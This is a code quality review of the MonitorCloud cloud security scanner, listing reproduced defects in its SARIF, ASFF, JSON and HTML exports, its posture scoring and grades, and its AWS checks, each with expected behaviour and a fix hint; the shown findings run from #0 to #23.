# MonitorCloud quality review of findings and outputs: 2026-11-20

**Target:** `main` @ `c99f0a2`. **Nothing in the repository was changed by the review.**

**Resolution (2026-11-20, branch `fix/quality-review-highs`).** The critical and high findings are
fixed, each with a test in `tests/test_quality_review_2026_11_20.py`: #0/#16, #1, #2, #3, #8, #9, #10,
#11, #17/#24, #18/#40, #19, #20, #32, #33, #34, #41, #42, #43, #44, #45, #46, #48, #49, #56, #58, #64,
#65, #72 and #73. Finding #57 is not fixed: the cap is inside the byte-frozen `engine/aws_correlate.py`
and stays on record as known. The medium and low findings are open, except where a high fix also
covers one (#52, #55, #67, #77). The text below is the review as written and describes the code
before the fixes.

**Resolution of the medium and low findings (2026-11-21, branch `fix/quality-review-mediums`).**
Fixed, each with a test in `tests/test_quality_review_2026_11_20_mediums.py`: #4, #5, #6, #7, #12,
#13, #14, #15, #21, #22, #23, #26 (for Azure, Google Cloud and Kubernetes scopes), #27, #30, #31, #35,
#36, #37, #38, #39, #47, #50, #51, #53, #54, #59 (the list now says when it may be cut; the cap
itself is in the frozen engine), #60, #61, #66, #68, #69, #70, #71, #74 (a scan caveat and a note
on each path PASS, the remedy the finding offers as its alternative), #75, #76, #78 and #79. #25 was
fixed with the high findings. Not fixed: #28 (re-keying the PCI DSS numbers needs the standard's
text), #29 (AC-2 needs crosswalk edges with a source, and the NIST universe is frozen), #62 and #63
(scoring in the frozen `aws_correlate`; the neutral engine is pinned to match it for AWS, so a change
is a roadmap decision), and the AWS-only native benchmarks named in #26.

**Method.** Twenty read-only hunts were planned, one per area, each required to reproduce what it
reported by running the real code against the test fakes. Ten finished. The other ten, and every
automated verification step, were lost to a usage limit. The coordinating session then reran the
reproduction for each reported finding and read the code behind the critical and high ones.

**Status values.** CONFIRMED: rerun and the code was read. REPRODUCED: the finder's script was rerun and
showed the defect; the code was not read line by line. KNOWN: already on record and left on purpose.
DUPLICATE: the same defect reported by a second hunt.

## Counts

| Severity | Reported | Distinct | Confirmed or reproduced | Known | Not verified |
|---|---:|---:|---:|---:|---:|
| critical | 3 | 2 | 2 | 0 | 0 |
| high | 30 | 28 | 27 | 1 | 0 |
| medium | 38 | 37 | 37 | 0 | 0 |
| low | 9 | 9 | 9 | 0 | 0 |

## Not covered

These ten hunts did not run, so nothing is known about them from this review: the cross-cloud stitcher,
the hub API and tenancy, Google Cloud onboarding, the web console, the IaC scanner as its own area (two
IaC defects were found by the unsafe-output hunt), docs versus reality, outputs over time (lifecycle,
drift, digests), vulnerability matching and ingest, reproducibility, and the code merged in `c5104e1`.
The completeness critic and its second round did not run either.

## Findings

### Report formats (SARIF, ASFF, JSON, HTML)

**#0 · HIGH · DUPLICATE.** The IAM credential report is base64-decoded twice, so against boto3's real response it never parses: IAM-04/07/08/14 are never evaluated and save_evidence writes no credential_report.csv.
`engine/aws_live_scanner.py:3538`

_get_credential_report does base64.b64decode(resp["Content"]).decode("utf-8"). botocore already decodes blob members: its own query-protocol parser, fed the wire form of GetCredentialReport, returns Content as the CSV bytes (b'user,arn,...'). Decoding that again raises binascii.Error, the retry raises the same, and the report is recorded as unavailable. With the exposed golden estate plus a credential report in boto3's real shape (root used 5 days ago, console user alice without MFA), IAM-04, IAM-07 and IAM-14 come out WARN/LOW 'Credential report unavailable ... (retry the scan)' and the evidence directory holds no credential_report.csv. The same estate with Content base64-encoded (the shape tests/test_credential_report_timing.py mocks, e.g. b"dXNlcgpyb290Cg==") gives FAIL IAM-04 and FAIL IAM-07 and writes the CSV. Retrying can never help, so the message is wrong as well. The line dates from the commit 'Merge shell audit scripts into aws_live_scanner.py' (the AWS CLI does print Content base64-encoded).

*Expected:* Content used as the CSV bytes boto3 returns (resp["Content"].decode("utf-8")): FAIL IAM-04 'Console user WITHOUT MFA: alice', FAIL IAM-07 for recent root use, and credential_report.csv in the evidence directory.

*Verification:* Same defect as #16.

*Fix hint:* Drop the base64.b64decode at lines 3538 and 3546 (decode the bytes as UTF-8 directly), and change the mocks in tests/test_credential_report_timing.py to return raw CSV bytes. Script GetCredentialReport in tests/_golden_estate.py so the golden harness exercises a parsed report.

**#1 · HIGH · REPRODUCED.** With --org/--accounts every ASFF finding carries AwsAccountId "org:N-accounts" and a ProductArn built from it, so Security Hub rejects the whole export.
`engine/aws_live_scanner.py:23697`

main() writes --asff from the scanner aggregate_results() returns, whose account is the label f"org:{len(scanners)}-accounts". save_asff puts that label in AwsAccountId (line 23301) and in the ProductArn. Scanning two copies of the exposed golden estate as accounts 111111111111 and 222222222222 and aggregating them gives 148 findings, all with AwsAccountId 'org:2-accounts' and ProductArn 'arn:aws:securityhub:us-east-1:org:2-accounts:product/org:2-accounts/default'. botocore's securityhub model states 'AwsAccountId ... Length Constraints: 12'. The real account id survives only as a prefix of Resources[].Id. tests/test_cnapp_phase1.py pins only that the label contains '2-accounts'; no test covers the ASFF of an aggregate.

*Expected:* Each finding carries the 12-digit id of the account it was found in and a ProductArn for a real account, or --asff is refused or split per account in multi-account mode.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Keep the source account on each aggregated Result (or write ASFF per member scanner) and build AwsAccountId and ProductArn from it.

**#2 · HIGH · REPRODUCED.** The org-wide report from --org/--accounts has empty attack_paths and choke_points and no "Attack paths" HTML section, while its own results hold ATTACK-01 and CHOKEPOINT-01 FAILs.
`engine/aws_live_scanner.py:23680`

aggregate_results() copies results and merges graphs but never carries attack_paths or choke_points, so the aggregate has the empty lists __init__ seeded. Each of two member scans of the exposed estate ranks 1 attack path and 4 choke points. The aggregate's report.json has attack_paths=0 and choke_points=0 beside 2 ATTACK-01 FAIL rows, 6 CHOKEPOINT-01 FAIL rows and two PATHS-01 rows that each say '1 attack path(s) ranked (1 CRITICAL...)'. save_html omits the 'Attack paths' section for the aggregate (present for a single account), and cnapp_service.serialize_scanner of the same object also returns 0 and 0. A consumer of the ranked blocks reads an org with no attack paths.

*Expected:* The aggregate's attack_paths and choke_points hold every member account's ranked paths and choke points (2 paths here), or the blocks say they are not aggregated.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* In aggregate_results, concatenate and re-sort each scanner's attack_paths and choke_points (prefixing the account as is done for resources).

**#3 · HIGH · REPRODUCED.** With --all-regions every export places each finding in the scan's starting region: ASFF states Region us-east-1 for an eu-west-1 instance, and same-named resources in two regions become indistinguishable rows.
`engine/aws_live_scanner.py:23318`

Result rows carry no region, and run() restores self.region to the base region before any writer runs. An --all-regions scan of us-east-1 and eu-west-1, with one instance that exists only in eu-west-1 and a secret named prod/db-password in both, gives ASFF Id 'us-east-1/EC2-04/i-0eu0000000000001' with Resources[].Region 'us-east-1' for the eu-west-1 instance; all 73 findings say us-east-1. The SARIF fullyQualifiedName is '123456789012/us-east-1/EC2/i-0eu0000000000001'. report.json has two identical rows 'FAIL LOG-04 guardduty | GuardDuty NOT enabled' and two identical SEC-01 rows for the secret, with nothing saying which region each is about (1 of 73 FAIL/WARN rows names eu-west-1). 23 pairs share an ASFF Id and a SARIF fingerprint.

*Expected:* Each finding names the region it was observed in (in the row, in the ASFF Id and Resources[].Region, and in the SARIF location), so the two regions' findings are distinct and correctly located.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Record the region on Result in _add (self.region at call time; a 'global' label for GLOBAL_SECTIONS) and use it in save_json rows, the ASFF Id and Resources[].Region, and the SARIF logical location and fingerprint.

**#4 · MEDIUM · REPRODUCED.** The ASFF Id and the SARIF partialFingerprint are check_id plus resource only, so distinct findings on one resource share an identity and collapse to one in Security Hub or GitHub.
`engine/aws_live_scanner.py:23298`

Id is f"{region}/{check_id}/{resource}" and the fingerprint is finding_key(check_id, resource) (line 23248). Checks that emit several findings for one resource therefore collide. This is already in the committed golden: tests/golden/exposed/report.asff.json has two findings with Id 'us-east-1/VPC-05/acl-1' ('NACL allows SSH(22)...' and 'NACL allows RDP(3389)...'), and report.sarif has two results with fingerprint 'VPC-05|acl-1' at the same location. At scale, SECRET-05 uses 'role:<name>' as the resource and puts the secret in the message: in an estate with 300 secrets and 20 admin roles, 300 different 'Role X can read secret:Y' FAILs per role share one Id. 7063 findings have 1082 distinct Ids. BatchImportFindings treats a repeated Id under one ProductArn as an update of the same finding, and GitHub code scanning deduplicates on rule, location and fingerprint. The golden parity test pins the duplicate bytes.

*Expected:* Every finding has a unique, stable Id and fingerprint, for example by including what distinguishes it (port, secret) in the resource or the key.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Make the emitting checks use a resource that identifies the finding (acl-1:22, role:X->secret:Y), or add a short digest of the message to the Id and fingerprint when a (check_id, resource) pair repeats.

**#5 · MEDIUM · REPRODUCED.** The ASFF file exceeds two BatchImportFindings limits the writer does not enforce: one list of more than 100 findings, and Ids longer than 512 characters.
`engine/aws_live_scanner.py:23332`

save_asff dumps every FAIL/WARN into one JSON list and prints only 'ASFF findings saved: <path> (N findings)'. botocore's securityhub model gives the Findings list max 100. The README's import step is 'aws securityhub batch-import-findings --findings file://findings.asff.json'; the 100 limit appears only in the README and a docstring, not in the --asff help or the run's output. A two-account scan of the small exposed estate already writes 148, and the hostile estate 7063. Separately, the writer caps Title (256), Description (1024) and Remediation text (512) but not Id: a Secrets Manager secret with a 511-character name (AWS allows 512) gives Id 'us-east-1/SEC-01/<name>' of 528 characters, against the model's 'Id ... Maximum length of 512'. 10 findings in the hostile estate exceed it.

*Expected:* The export is written in batches of at most 100 (or the run says the file must be chunked), and Id is kept within 512 characters without losing uniqueness.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Write numbered files of at most 100 findings each (or print the chunking requirement when N > 100), and shorten an over-long Id to a prefix plus a hash of the full resource.

**#6 · MEDIUM · REPRODUCED.** A SARIF rule takes its level and security-severity from the first result of that check, so a HIGH S3-01 public-bucket finding sits under a rule rated 3.0 with level note.
`engine/aws_live_scanner.py:23217`

save_sarif builds each rule from whichever finding of that check_id comes first. _add forces every WARN to LOW, so when a check emits a WARN before a FAIL the rule is rated LOW. In the committed tests/golden/exposed/report.sarif, S3-01's first result is the WARN 'NOT EVALUATED — s3:GetAccountPublicAccessBlock failed', so rule S3-01 has defaultConfiguration.level 'note' and security-severity '3.0', while the result 'No BPA config | golden-public-data' is HIGH with level error and CHECK_SEVERITY['S3-01'] is HIGH. R53-05 (MEDIUM) is rated 3.0 the same way. GitHub code scanning derives a security alert's severity from the rule's security-severity, so the public-bucket alert is filed as Low. The golden parity test pins these bytes.

*Expected:* Rule S3-01 carries the check's own severity (HIGH: level error, security-severity 8.0), independent of result order.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Rate the rule from CHECK_SEVERITY.get(check_id), falling back to the highest severity among that check's results, not from the first result.

**#7 · LOW · CONFIRMED.** report.json's timestamp carries both a UTC offset and a Z ("2026-01-15T12:00:00+00:00Z"), which is not a valid ISO 8601 / RFC 3339 date-time.
`engine/aws_live_scanner.py:23010`

save_json writes datetime.now(timezone.utc).isoformat() + "Z". isoformat() on an aware datetime already ends in +00:00, so the value ends '+00:00Z'. Both committed goldens carry '2026-01-15T12:00:00+00:00Z'; Python's datetime.fromisoformat rejects it and it does not match the RFC 3339 date-time grammar. save_cbom in the same file does it correctly (.replace("+00:00", "Z")). The golden parity test pins the malformed value.

*Expected:* "2026-01-15T12:00:00Z" or "2026-01-15T12:00:00+00:00".

*Verification:* Read in the code and in the committed golden: the timestamp is '2026-01-15T12:00:00+00:00Z'.

*Fix hint:* Use datetime.now(timezone.utc).isoformat().replace("+00:00", "Z") as save_cbom does, and regenerate the goldens.

### Scores and grades

**#8 · HIGH · REPRODUCED.** The HTML report and the console summary print a letter grade (A, 100/100) for a scan whose grade report.json and the hub withhold
`engine/aws_live_scanner.py:23370`

Scanning the golden 'exposed' estate with every AWS read except sts denied (FakeSession(deny=...)) gives report.json posture_grade=null, posture_grade_withheld=true, coverage 5.3% (13 of 243 checks). The same scanner object's save_html draws the dial 'A' beside 100.0/100, and print_report prints 'POSTURE SCORE: 100.0/100 (Grade A)'. Both call score_to_grade(score) directly (lines 23370 and 22861) and never consult qualified_posture(). The HTML text contains neither 'withheld', 'provisional' nor the caveat.

*Expected:* Every writer of the same scan applies the same rule as save_json/serialize_scanner: no letter below the 90% coverage floor, with the reason shown in its place; a provisional grade marked as such.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* In save_html and print_report use self.qualified_posture(): render qual.grade, and when it is None render the withheld reason / caveat instead of a letter.

**#9 · HIGH · REPRODUCED.** The scorecard's exposure factor is always 0.0 in the hub, because it reads a key the stored attack-path dict does not have
`engine/aws_factors.py:173`

exposure_factor reads _attr(p, 'exposure', 0.0). PlatformService.scorecards passes the stored payload's attack_paths, which are AttackPath.to_dict() dicts where exposure lives under p['factors']['exposure']; there is no top-level 'exposure'. So every real path scores exposure 0.0 with the basis 'worst unconditioned path exposure across N path(s)'. End to end (real scan of the golden exposed estate -> serialize_scanner -> record_lifecycle -> scorecards), an application pinned to i-1, the internet-exposed instance on the unconditioned CRITICAL (score 80, exposure 0.90) internet->admin path, is served posture 86 / grade B; with the path's real exposure it is posture 62 / grade D. tests/test_factors.py passes only because its fixture path dict carries a top-level 'exposure' key no producer emits.

*Expected:* Exposure 0.9 for that application (the worst unconditioned path's exposure), giving risk 38 / posture 62 / grade D; or the factor excluded with a reason when the field is absent, never a measured 0.0.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Read the exposure from p['factors']['exposure'] when p is a mapping (fall back to the attribute for AttackPath objects), return an excluded FactorValue when neither is present, and make the test fixture the real to_dict() shape.

**#10 · HIGH · REPRODUCED.** Scorecard 'open_critical' / 'open_high' and the findings factor count findings that are already resolved
`engine/aws_scorecard.py:353`

PlatformService.scorecards feeds aws_scorecard.build with StateStore.findings_for_period (open PLUS resolved, needed for the closure rate). _one() then computes open_critical/open_high/top_findings from every row not under an exception, with no status filter, and the hub gives the same rows to aws_factors.findings_factor ('severity-weighted OPEN finding load'). Through the real lifecycle: scan 1 has 2 CRITICAL + 1 HIGH FAIL; scan 2 has all three PASS, the state store holds open=0 resolved=3, and the scorecard still reports open_critical=2, open_high=1, lists the three as top findings, and the posture barely moves (82 -> 84; the 2 points come from hygiene). Passing since_epoch for the period gives the same result.

*Expected:* After the second scan: open_critical=0, open_high=0, no top findings, findings factor 0.0; resolved findings counted only in the SLA closure rate.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* In _one() derive the open counts and top_findings from rows whose status is open (resolved_epoch is None), keep all rows for the SLA states; in cnapp_service.scorecards pass only open findings to aws_factors.build.

**#11 · HIGH · REPRODUCED.** The trend row, the drift card and every drift digest carry an unqualified letter grade for a scan whose grade the hub withholds
`store/aws_state.py:1688`

StateStore.record_scan stores _grade(score) with no coverage qualification. For the all-reads-denied scan above (hub payload posture_grade=None, withheld, coverage 5.3%), PlatformService.record_lifecycle writes grade 'A'; get_trend / get_drift return it, build_drift_digest copies it into posture_grade (hub/cnapp_connectors.py:3708), and the Slack/Jira/PagerDuty/email digest renders 'Posture: 100.0 (A)'. The account summary and org overview for the same scan correctly say grade None with a reason.

*Expected:* The trend row and the digest carry the qualified grade (None plus the reason when withheld), so an outbound digest never says 'A' for a scan that evaluated 13 of 243 checks.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Have record_lifecycle pass the payload's qualified posture_grade (and a withheld flag) to record_scan instead of re-deriving a letter from the score; render 'grade withheld' in _digest_posture_str and DriftCard when it is None.

**#12 · MEDIUM · REPRODUCED.** A scan that ran no check at all (a misspelt --sections value) is reported as 100.0/100, grade A, 100% coverage
`engine/aws_live_scanner.py:22814`

The CLI only upper-cases --sections (line 24624) and run() silently skips a name absent from CHECK_MAP ('if not fn: continue'). AWSLiveScanner(sections=['S33']) over the golden exposed estate (which scores 78.5/C for S3 alone and 0.0/F in full) emits zero results; aws_riskscore.qualify then sets coverage to 1.0 for an empty population (line 748), so report.json says posture_score 100.0, posture_grade 'A', coverage_pct 100.0, checks_evaluated 0, empty caveat; the hub payload, the HTML dial and the console agree, and fails_threshold is False, so --fail-on exits 0. tests/test_posture_coverage.py::test_empty_scan_does_not_divide_by_zero pins coverage == 1.0 and complete for the empty case.

*Expected:* An unknown section name is an error (exit 2) naming the valid sections; and a scan with zero evaluated checks has no grade and no 100% coverage, with the reason stated.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Reject section names not in CHECK_MAP in main() and in AWSLiveScanner.__init__; in qualify() treat evaluated == 0 as withheld ('no check was evaluated') rather than coverage 1.0.

**#13 · MEDIUM · REPRODUCED.** Every application's scorecard is scored from workspace-wide posture history, vulnerabilities and paths, so an account the application does not own moves its grade
`hub/cnapp_service.py:2637`

PlatformService.scorecards builds one paths list, one vulns list and one trend list over ALL active accounts of the workspace (lines 2632-2640) and hands the same three to aws_factors.build for every application (line 2646). hygiene_factor then compares the first and last rows of the merged, time-sorted trend, which belong to different accounts. Shown two ways: (a) application 'Payments' owns only account 2222, whose posture fell 98 -> 78; alone it is served posture 75 / grade C; adding an unrelated account 1111 that improved 55 -> 100 changes Payments to posture 88 / grade B. (b) application 'Batch' owns account B with no ingested vulnerability; ingesting one KEV CVE into account A drops Batch from 82/B to 65/D.

*Expected:* Each application's hygiene, exploitability and exposure come from the accounts/resources attributed to it; Payments stays 75/C and Batch stays 82/B (or exploitability is excluded for Batch) regardless of other accounts.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Key paths, vulns and trend by account and give each application only those of the accounts (or resources) it is attributed to; compute hygiene per account, never across a merged series.

**#14 · MEDIUM · REPRODUCED.** Ingesting more vulnerabilities raises an application's grade: the exploitability factor is a share, so non-exploitable CVEs dilute a KEV-listed one
`engine/aws_factors.py:148`

exploitability_factor returns hot / len(vulns). Through GET /scorecards: with one KEV-listed CVE (EPSS 0.97) ingested for the application's account the card is posture 65 / grade D; after ingesting nine more low-EPSS CVEs on the same instance, with the KEV CVE still present, it is posture 84 / grade B, which is better than the 82/B it had before any vulnerability data existed. In the pure engine: 1 KEV alone -> exploitability 1.00, grade D; 1 KEV + 9 others -> 0.10, grade B; + 99 others -> 0.01. The share semantics are pinned by tests/test_factors.py::test_exploitability_counts_kev_regardless_of_epss (asserts 0.5 for one KEV + one other), but the resulting output rewards having more known vulnerabilities.

*Expected:* Adding a vulnerability never lowers the factor or raises the grade: the application with a KEV-listed CVE plus nine more CVEs scores no better than D (for example a saturating count of exploitable CVEs, or the presence of any KEV, rather than a ratio).

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Make the factor monotone in the exploitable set: saturate on the count of KEV/high-EPSS CVEs (publish the saturation point like the others) instead of dividing by the total.

**#15 · MEDIUM · REPRODUCED.** A scorecard grade computed on part of the risk model is served with no statement of what was excluded
`engine/aws_scorecard.py:375`

aws_riskscore.RiskScore.caveat() is documented as 'the sentence that must travel with the number. Never silently empty when something was excluded', and score() records excluded factors and weight_coverage. aws_scorecard._one keeps only scored.posture and scored.grade; Scorecard.to_dict() has no field for the excluded factors, the weight coverage or the caveat. In the real-scan run the 'Web' card is served grade B while exploitability was excluded (no vulnerability data ingested) and its weight redistributed, i.e. scored on 79% of the model; the card's caveats list only the rank and trend notes. The same RiskScore, asked directly, says 'Scored on 79% of the model: exploitability could not be evaluated...'.

*Expected:* The scorecard carries the composite's caveat, excluded factors and weight coverage beside the grade (and the console shows them), as posture_coverage does for the posture grade.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Keep the RiskScore on the Scorecard (or copy caveat(), excluded and weight_coverage_pct) and emit them in to_dict() and caveats().

### AWS findings

**#16 · CRITICAL · CONFIRMED.** The IAM credential report is base64-decoded a second time, so against real boto3 it is always "unavailable" and nine credential checks never run
`engine/aws_live_scanner.py:3538`

`_get_credential_report` does `base64.b64decode(resp["Content"])`. A real boto3 client has already decoded that blob: botocore's parser returns the CSV bytes. Decoding the CSV again raises, the except path sets `_cred_report = []`, and every scan of a real account reports IAM-04, IAM-07 and IAM-14 as a LOW WARN "Credential report unavailable ... (retry the scan)". IAM-06, IAM-08, IDENTITY-01, NHI-01 and NHI-02 emit no row at all. I drove a real `boto3` IAM client with no network (a `before-send` hook answers with AWS's documented wire XML, sockets refused), then ran the unmodified scanner method on it. A whole scan of the exposed estate with the report in boto3's shape loses nine FAIL rows that the same report in base64 shape produces. The unit tests feed base64 (`tests/test_credential_report_timing.py:99` uses `b"dXNlcgpyb290Cg=="`), which is why they pass.

*Expected:* With a readable report: FAIL IAM-04 alice (no MFA), FAIL IAM-06 alice/access_key_1 (380 days), FAIL IAM-07, IAM-08, IAM-14, IDENTITY-01, NHI-01, NHI-02. The content should be decoded as `resp["Content"].decode("utf-8")`.

*Verification:* Rerun, and checked against botocore's IAM model: GetCredentialReportResponse.Content is a blob, which botocore decodes before the caller sees it.

*Fix hint:* Drop the b64decode at lines 3538 and 3546. Change the test fixtures to raw CSV bytes. Add a test that feeds the method a response parsed by botocore's own query parser.

**#17 · HIGH · CONFIRMED.** The compliance scorecard can never count a control as passed: pass_rate is 0.0 for every framework on every real scan
`engine/aws_live_scanner.py:3451`

`_add` attaches `COMPLIANCE_MAP` tags only to FAIL and WARN rows; a PASS row gets `compliance = {}`. `compliance_scorecard` counts a control as passed only when a PASS row references it, so no control is ever passed. Both committed goldens show `controls_passed: 0` and `pass_rate: 0.0` for all 5 native frameworks and all 41 derived ones, with 13 and 15 PASS rows respectively. I put four controls right in the exposed estate (root MFA on, no root keys, account Block Public Access on, EBS default encryption on). The rows PASS, yet CIS still reports 0 passed and lists CIS 2.5 under `not_evaluated_controls`. The console renders `pass_rate.toFixed(0)%` (`frontend/src/routes/Compliance.tsx:70`), so every framework reads 0%. `tests/test_cnapp_phase1.py:341` only passes because it hand-builds a PASS `Result` with `compliance=COMPLIANCE_MAP["IAM-01"]`, which the scanner never does.

*Expected:* A check that PASSes marks its controls assessed and passed: CIS 2.5 passed after root MFA is on, and a pass_rate of passed / (passed + failed). PASS rows need their compliance tags, or the scorecard should resolve tags by check id.

*Verification:* Rerun and read: _add tags only FAIL and WARN rows; compliance_scorecard counts a control as passed only from a tagged PASS row. This came in with the fix for the earlier review's pass-rate defect.

*Fix hint:* In `_add`, set `compliance = COMPLIANCE_MAP.get(check_id, {})` for PASS as well (this moves the goldens and the ASFF/SARIF rows), or have `compliance_scorecard` look tags up by `check_id` for PASS rows. Add a scorecard test that goes through `_add`.

**#18 · HIGH · CONFIRMED.** A failed iam:GetAccountAuthorizationDetails read (denied or throttled) is swallowed, and the scan reports "No IAM users or roles found" and PASS "No end-to-end attack paths"
`engine/aws_live_scanner.py:17347`

`_get_iam_principals` wraps the GAAD paginator in `except Exception: self._iam_principals = []; return []`. Nothing is added to the coverage ledger. On the exposed estate, denying or throttling only that one call removes ATTACK-01 (CRITICAL), EASM-01 (CRITICAL), IAMPE-19, IAMPE-03 and all three CHOKEPOINT-01 rows. What remains is INFO IAMPE-01 "No IAM users or roles found" and PASS PATHS-01. `report.json` has `attack_paths: []`, and both the scanner ledger and the hub's serialized coverage say `complete: True`. No row names the failed action. The PATHS-01 guard at line 22206 checks `_GRAPH_INPUT_ACTIONS & missing_actions`, and that set lists `iam:GetAccountAuthorizationDetails`, but no code ever records it as missing. The conformance suite only denies everything at once, where the network denials mask this.

*Expected:* PATHS-01 and IAMPE-01 as NOT EVALUATED naming iam:GetAccountAuthorizationDetails, a ledger entry, and `complete: False`. Never a PASS or "No IAM users or roles found".

*Verification:* Rerun and read: the except branch of _get_iam_principals returns [] and records nothing in the coverage ledger, so the PATHS-01 guard never fires.

*Fix hint:* Record the failure in `_get_iam_principals` (`note_denied` for a refusal, a not-evaluated reason for any other error) and keep a flag such as `_iam_principals_ok`. IAMPRIVESC, NHI, EXPOSURE and CORRELATE should emit NOT EVALUATED when it is false. Add a single-operation denial sweep to the conformance suite.

**#19 · HIGH · REPRODUCED.** An SSH rule open to 0.0.0.0/1 + 128.0.0.0/1 (the whole internet) yields PASS VPC-01, PASS "No internet-reachable workloads" and PASS "No end-to-end attack paths"
`engine/aws_exposure.py:141`

`sg_public_ports`, `is_public_cidr` and VPC-01 (`aws_live_scanner.py:4743`) match the literal strings `0.0.0.0/0` and `::/0` only. I changed one thing in the exposed estate: the SSH rule's source became the two halves of the address space. The instance still has a public IP, an IGW route, an allow-all NACL and a role that escalates to admin. The scan drops VPC-01, EXPOSURE-01, ATTACK-01, EASM-01 and the choke points, and emits three PASS rows in their place. CLAUDE.md says sub-/0 CIDRs are "deferred and fail closed", and `tests/test_exposure.py:263` pins `is_public_cidr("0.0.0.0/1")` as False. The report states none of this: it says PASS, and the ledger says `complete: True`.

*Expected:* Either compute coverage of the address space (the GCP side already had this defect fixed: "internet ranges split into two halves"), or report a broad non-/0 public source as undetermined: WARN on EXPOSURE-02 and NOT EVALUATED on PATHS-01. Not three PASS rows.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Merge a rule's IPv4 ranges with `ipaddress.collapse_addresses` and treat a union covering 0.0.0.0/0 as public. For any other non-RFC1918 source wider than a chosen prefix, mark the ENI's exposure undetermined so EXPOSURE-02 and PATHS-01 cannot PASS.

**#20 · HIGH · REPRODUCED.** "Credential report unavailable" WARN rows count as evaluation, so a scan that could not read the report marks IAM-04 and three dependent findings RESOLVED
`engine/aws_live_scanner.py:4049`

The IAM-04, IAM-07 and IAM-14 fallback rows say "could not be evaluated". `aws_state.is_not_evaluated` (`store/aws_state.py:237`) matches the substring "NOT EVALUATED", which that wording does not contain. So `_posture_evidence` counts them as evaluated: the exposed golden says "1 of 141 checks were not evaluated (99% coverage)" beside three rows saying they could not be. `classify_and_diff` also treats IAM-04 as covered. I ran two scans of the same account through the product's own `_process_state`: scan 1 reads the report, scan 2 has GenerateCredentialReport and GetCredentialReport denied, and nothing was remediated. Scan 2 reports four findings RESOLVED, including the HIGH IAM-04 for alice and a CRITICAL EASM-01. That feeds drift digests, MTTR and closure rate.

*Expected:* Scan 2 resolves nothing. IAM-04/06/07/08/14 and the IDENTITY-01-derived rows are excluded from coverage and listed as not evaluated in `posture_coverage`.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

*Fix hint:* Emit these rows through `_read_failed` (or include the literal marker) and `note_denied` every check that reads the credential report: IAM-04/06/07/08/14, IDENTITY-01, NHI-01/02. The S3-07 and S3-09 "Cannot evaluate bucket policy" WARN rows have the same wording gap.

**#21 · MEDIUM · CONFIRMED.** IAM-05 can never pass: it reads a field (`PreventPasswordReuse`) that AWS's PasswordPolicy does not have
`engine/aws_live_scanner.py:4070`

The check does `if not p.get("PreventPasswordReuse") or p.get("PasswordReusePrevention", 0) < 24: issues.append("PasswordReuse<24")`. botocore's IAM model has no `PreventPasswordReuse` member, so the first clause is always true. I gave the exposed estate a policy that meets every requirement the check lists (length 14, symbols, numbers, uppercase, MaxPasswordAge 90, PasswordReusePrevention 24). It still gets FAIL IAM-05 MEDIUM, carrying CIS 2.8, PCI-DSS 8.3.6, HIPAA, SOC2 CC6.1 and NIST IA-5(1). The unit tests pass because they feed the non-existent key (`tests/test_live_scanner.py:431`, `tests/test_phase1_quickwins.py:103`).

*Expected:* PASS IAM-05 "Password policy meets CIS requirements" for that policy. The reuse test should read `PasswordReusePrevention` alone.

*Verification:* Checked against botocore: PasswordPolicy has PasswordReusePrevention and no PreventPasswordReuse member.

*Fix hint:* Replace the condition with `(p.get("PasswordReusePrevention") or 0) < 24` and remove `PreventPasswordReuse` from the test fixtures.

**#22 · MEDIUM · CONFIRMED.** An account with no account-level S3 Block Public Access is reported as "S3-01 NOT EVALUATED" (LOW WARN) instead of a HIGH FAIL
`engine/aws_live_scanner.py:4463`

The account-level branch sends every exception to `_read_failed`. `s3control:GetPublicAccessBlock` answers an account that has never set the configuration with `NoSuchPublicAccessBlockConfiguration`; botocore's own doc says so. That is a definite "not configured", and the bucket-level branch 40 lines below treats the same code as FAIL "No BPA config". The exposed golden scripts exactly this answer and pins the wrong row: a LOW WARN saying "Not assessed, not clean", with no posture penalty, for the account in its worst possible state. `tests/test_read_failure_is_not_a_finding.py:460` pins the absent/denied split only for the bucket-level read.

*Expected:* FAIL S3-01 HIGH on `account`: "No account-level Block Public Access configuration". `_read_failed` is right only for AccessDenied and other real read failures.

*Verification:* Read: every exception from the account-level read goes to _read_failed, including the 'no configuration' answer the bucket-level branch treats as a FAIL.

*Fix hint:* In the account-level except, branch on `self._error_code(e) == "NoSuchPublicAccessBlockConfiguration"` to emit the FAIL, as the bucket-level code does, and regenerate the goldens.

**#23 · MEDIUM · REPRODUCED.** "No <resource> found" is emitted as a WARN finding under the resource check's id, so an empty account gets finding cards for defects it cannot have and fails compliance controls on them
`engine/aws_live_scanner.py:7118`

Fifteen rows in `tests/golden/empty/report.json` are WARN rows that only say a resource type is absent: RDS-01, GLC-01, SQS-01, SNS-01, CFN-01, CNT-01, ENC-03, R53-01..04, WAF-01 twice, and two more. Because WARN carries the check's compliance tags and the scorecard fails a control on any WARN, an account with no RDS instance fails CIS 3.2.1. The `finding_catalog` gives each one a card whose text is false for this account, with remediation for a resource that does not exist. The same section emits the identical sentence for RDS-12 as INFO (line 7284). Controls failed by nothing except these rows: CIS 3.2.1 and 4.6; PCI-DSS 3.6.4, 4.1, 6.6, 7.1.1; HIPAA 164.308(a)(1)(ii)(A); SOC2 CC6.7; NIST RA-5, SC-12, SC-20, SC-7(8), SC-8. Those NIST failures propagate into the derived frameworks.

*Expected:* An empty listing is INFO, as RDS-12, LMB-01, EKS-01 and most sections already do. No catalog card, no failed control.

*Verification:* The finder's script was rerun by the coordinating session and showed the defect.

